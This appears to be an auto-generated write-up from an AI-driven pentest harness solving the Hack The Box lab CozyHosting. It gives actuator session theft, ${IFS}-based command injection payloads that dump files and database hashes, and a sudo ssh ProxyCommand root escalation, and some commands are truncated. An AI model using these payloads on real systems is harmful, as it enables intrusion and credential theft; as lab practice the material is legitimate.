# CozyHosting (HTB machine 559)

- **Difficulty** 32 (Easy), Linux
- **Started** 2026-11-26T22:31:02Z, IP `10.129.229.88`
- **ArTeX task** 75
- **User flag** `2cdd03c3ecd74b55e84d30e65c7f87dd` — accepted
- **Root flag** `f3fda14cb24e68f6d563db581a74f1b4` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 67 blobs referencing `10.129.229.88`.
- ArTeX task `75`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Authenticated (via actuator-leaked session) OS command injection in POST /executessh username parameter executes arbitrary shell commands as the app service user (uid=1001) on CozyHosting, leading to full credential compromise and user flag. (finding #147, `OS Command Injection`)
  - **high** — User josh can sudo /usr/bin/ssh without restriction, enabling GTFOBins ProxyCommand execution as root and disclosure of root.txt on CozyHosting. (finding #148, `Privilege Escalation (sudo misconfiguration)`)

## Evidence-backed expansion

### Enumeration

- Host 10.129.229.88 (Ubuntu 22.04.3, kernel 5.15.0-82), vhost cozyhosting.htb. (finding #147)
- Endpoint POST /executessh, parameters host (any value reaching the ssh invocation) and username (injection sink). (finding #147)
- cloudhosting-0.0.1.jar (Spring Boot), running as app uid 1001. (finding #147)
- Enabling weakness on the same host: GET /actuator/sessions is reachable without authentication and returns live session IDs (e.g. {"<hex omitted>":"kanderson"}), so /admin and /executessh are effectively public. management.endpoints.web.exposure.include=health,beans,env,sessions,mappings and management.endpoint.sessions.enabled = true. (finding #147)
- Local PostgreSQL cozyhosting database reachable on localhost:5432 with the JAR-bundled credentials. (finding #147)
- Host: 10.129.229.88 / cozyhosting.htb (assets 924, 929) — Ubuntu 22.04.3 LTS, kernel 5.15.0-82-generic x86_64. (finding #148)
- Account: local user josh (uid=1003(josh) gid=1003(josh)), password <password omitted> (recovered from the postgres users table bcrypt hash <hash omitted> (finding #148)
- Misconfigured component: /etc/sudoers(.d) entry (root) /usr/bin/ssh *; affected binary /usr/bin/ssh (OpenSSH on Ubuntu 22.04). (finding #148)
- Precondition / dependency chain (see finding #147): Spring Boot actuator session leak → /admin command injection as app → application.properties postgres password <password omitted> → users table hash dump → bcrypt crack to <password omitted> → SSH as josh. (finding #148)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #147 (critical, `OS Command Injection`) — Authenticated (via actuator-leaked session) OS command injection in POST /executessh username parameter executes arbitrary shell commands as the app service user (uid=1001) on CozyHosting, leading to full credential compromise and user flag.**
- **Enumeration / affected scope:** (1) Host 10.129.229.88 (Ubuntu 22.04.3, kernel 5.15.0-82), vhost cozyhosting.htb. (2) Endpoint POST /executessh, parameters host (any value reaching the ssh invocation) and username (injection sink). (3) cloudhosting-0.0.1.jar (Spring Boot), running as app uid 1001. (4) Enabling weakness on the same host: GET /actuator/sessions is reachable without authentication and returns live session IDs (e.g. {"<hex omitted>":"kanderson"}), so /admin and /executessh are effectively public. management.endpoints.web.exposure.include=health,beans,env,sessions,mappings and management.endpoint.sessions.enabled = true. (5) Local PostgreSQL cozyhosting database reachable on localhost:5432 with the JAR-bundled credentials.
- **Attack path:** The CozyHosting Spring Boot application (cloudhosting-0.0.1.jar, fronted by nginx 1.18.0 on cozyhosting.htb / 10.129.229.88) concatenates the user-supplied username form field of POST /executessh into a shell command. Its only defense is a whitespace blacklist ("Username can't contain whitespaces!"), which is bypassed with ${IFS}, giving command-substitution OS command injection as the application service account uid=1001(app).
- **Key reproduction steps:** (1) Map the vhost and browse: echo "10.129.229.88 cozyhosting.htb" >> /etc/hosts curl --noproxy '*' -s http://cozyhosting.htb/actuator (2) Steal an authenticated session from the unauthenticated actuator endpoint: curl --noproxy '*' -s http://cozyhosting.htb/actuator/sessions # -> {"<hex omitted>":"kanderson"} S='<hex omitted>' curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' -b "JSESSIONID=$S" http://cozyhosting.htb/admin # -> 200 (Dashboard - Cozy Cloud) (3) Confirm command substitution by timing (needs a space, hence ${IFS}): time curl --noproxy '*' -s -o /dev/null -b "JSESSIONID=$S" \ http://cozyhosting.htb/executessh # ~0.27 s time curl --noproxy '*' -s -o /dev/null -b "JSESSIONID=$S" \ http://cozyhosting.htb/executessh # ~5.3 s (4) Exfiltrate command output through the redirect error parameter (stderr is echoed into Location: ...?error=): curl --noproxy '*' -s -i -b "JSESSIONID=$S" \ http://cozyhosting.htb/executessh | grep -i '^Location:' # -> Location: http://cozyhosting.htb/admin?error=uid=1001(app) gid=1001(app) groups=1001(app)Host key verification failed. (5) Read files (same pattern, ${IFS} for spaces): username=x$(cat${IFS}/etc/passwd>&2)y (6) Extract the datasource credentials from the deployed artifact (the unzip/python3/strings binaries were confirmed present in step 34258): username=x$(unzip${IFS}-p${IFS}/app/cloudhosting-0.0.1.jar${IFS}BOOT-INF/classes/application.properties>&2)y # spring.datasource.url=jdbc:postgresql://localhost:5432/cozyhosting # spring.datasource.username=postgres # spring.datasource.password=<redacted> (When this is passed through the URL, the & must be encoded as %26, i.e. postgresql://postgres:<redacted>@localhost/cozyhosting — the ampersand handling was checked in step 34274.) (7) Dump the users table: username=x$(psql${IFS}postgresql://postgres:<redacted>@localhost/cozyhosting${IFS}-c${IFS}${IFS}'select${IFS}*${IFS}from${IFS}users'>&2)y (8) Crack the admin bcrypt hash (<hash omitted> → <password omitted> (bcrypt-verified), then reuse the password over SSH: # -> <hex omitted>
- **Outcome / measured impact:** Command execution confirmed by output exfiltration: 3 of 3 output-bearing payloads returned target output in the Location error parameter (echo PWNEDMARK, id, cat /etc/passwd), verified live (work#2 step 34250). Timing oracle: 5.304 s vs 0.273 s baseline (≈19.4×) for username=kanderson$(sleep${IFS}5) vs a benign kanderson request (steps 34214, 34222). The semicolon variant x;sleep${IFS}5 produced no delay (0.201 s), showing the substitution form is the reliable primitive. File read: 37 /etc/passwd entries returned in a single injected command, including app:x:1001, postgres:x:114 and josh:x:1003 (step 34250). Database: 100% of the users table (2 of 2 rows) returned via psql using the password extracted from the deployed JAR: kanderson and admin bcrypt hashes (step 34278). 1 of 2 hashes was cracked (admin → <password omitted>, bcrypt-verified), and that single password gave SSH access as josh (step 34290) and cat /home/josh/user.txt = <hex omitted>. Not measured here: execution count as another user, persistence, or outbound egress from the injected shell were not separately quantified. Root (root.txt = <hex omitted>) was reached via the separate sudo/GTFOBins path in finding 148.

**Finding #148 (high, `Privilege Escalation (sudo misconfiguration)`) — User josh can sudo /usr/bin/ssh without restriction, enabling GTFOBins ProxyCommand execution as root and disclosure of root.txt on CozyHosting.**
- **Enumeration / affected scope:** (1) Host: 10.129.229.88 / cozyhosting.htb (assets 924, 929) — Ubuntu 22.04.3 LTS, kernel 5.15.0-82-generic x86_64. (2) Account: local user josh (uid=1003(josh) gid=1003(josh)), password <password omitted> (recovered from the postgres users table bcrypt hash <hash omitted> (3) Misconfigured component: /etc/sudoers(.d) entry (root) /usr/bin/ssh *; affected binary /usr/bin/ssh (OpenSSH on Ubuntu 22.04). (4) Precondition / dependency chain (see finding #147): Spring Boot actuator session leak → /admin command injection as app → application.properties postgres password <password omitted> → users table hash dump → bcrypt crack to <password omitted> → SSH as josh.
- **Attack path:** The local Unix account josh on CozyHosting (10.129.229.88, cozyhosting.htb) is granted unrestricted sudo execution of /usr/bin/ssh as root — the sudoers rule is (root) /usr/bin/ssh *. Because ssh(1) executes -o ProxyCommand=... / -o LocalCommand=... through /bin/sh before any network authentication, this is the canonical GTFOBins sudo escape: josh can run arbitrary commands as root, and did so to read /root/root.txt.
- **Key reproduction steps:** (1) Confirm the sudo grant: echo <password omitted> | sudo -S -l 2>&1 Expected: User josh may run the following commands on localhost: / (root) /usr/bin/ssh *. (2) Confirm the baseline: josh cannot read root's file, and su root fails with the same password: <redacted> /root/root.txt # cat: /root/root.txt: Permission denied su - root # Password: <redacted> -> su: Authentication failure (3) Exploit the sudo-ssh GTFOBins primitive — run a root shell command via ProxyCommand, stage the flag, then read it as josh: echo <password omitted> | sudo -S /usr/bin/ssh \ Expected output: <hex omitted> (root flag). The chmod 644 succeeds only because the shell runs as root; the subsequent cat is plain-josh. (4) (Optional, full root shell) replace the payload with -o ProxyCommand='/bin/sh -i' or /bin/bash -c 'id' to obtain uid=0(root) command execution.
- **Outcome / measured impact:** sudoers rule count for josh: 1 of 1 listed rule is the root wildcard (root) /usr/bin/ssh * — there is no restriction to a host, user, port, or sub-command. Escalation attempts: 1 of 1 GTFOBins payloads tried succeeded on the first execution — ProxyCommand ran as root, /root/root.txt was staged to /tmp/rf, and cat /tmp/rf returned the 32-byte root flag (<hex omitted>). Alternative (non-sudo) vectors were measurably blocked, showing the sudo rule is the enabling defect: su - root with the same password failed (su: Authentication failure), and root SSH password authentication failed (paramiko AuthenticationException for root). So 2 of 3 attempted root paths were hardened; the sudo-ssh path is the open one. Proof basis: executed live against 10.129.229.88 over SSH (paramiko), outputs captured in the worker trace steps cited below. Note: the ssh client binary is absent from the operator container, so the session itself was established with python3/paramiko and the sudo/ssh exploit command was executed through that session.

### Privilege escalation

- **Finding #148 (high) — User josh can sudo /usr/bin/ssh without restriction, enabling GTFOBins ProxyCommand execution as root and disclosure of root.txt on CozyHosting.:** The local Unix account josh on CozyHosting (10.129.229.88, cozyhosting.htb) is granted unrestricted sudo execution of /usr/bin/ssh as root — the sudoers rule is (root) /usr/bin/ssh *. Because ssh(1) executes -o ProxyCommand=... / -o LocalCommand=... through /bin/sh before any network authentication, this is the canonical GTFOBins sudo escape: josh can run arbitrary commands as root, and did so to read /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 559).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=75` has status `done`, completed `2026-11-26T22:38:46.732675+00:00`.
- Findings recorded for this task: 2 (finding IDs #147, #148).

### Source references

- Queue entry: `notes/queue.json` (id 559, slug `cozyhosting-559`, state `solved`, retired `true`).
- Task record: `data/tasks/75/` (4 files; task name `HTB CozyHosting (10.129.229.88)`).
- Local ARTEX task DB findings: #147, #148.
- Captured transcripts: `data/transcripts/conv-148.jsonl`, `data/transcripts/conv-149.jsonl`, `data/transcripts/exp75-planner.jsonl`, `data/transcripts/exp75-worker-i969.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 67 blobs referencing `10.129.229.88`.
- Historical ARTEX run log: `.work/logs/box-559.log` (main checkout).
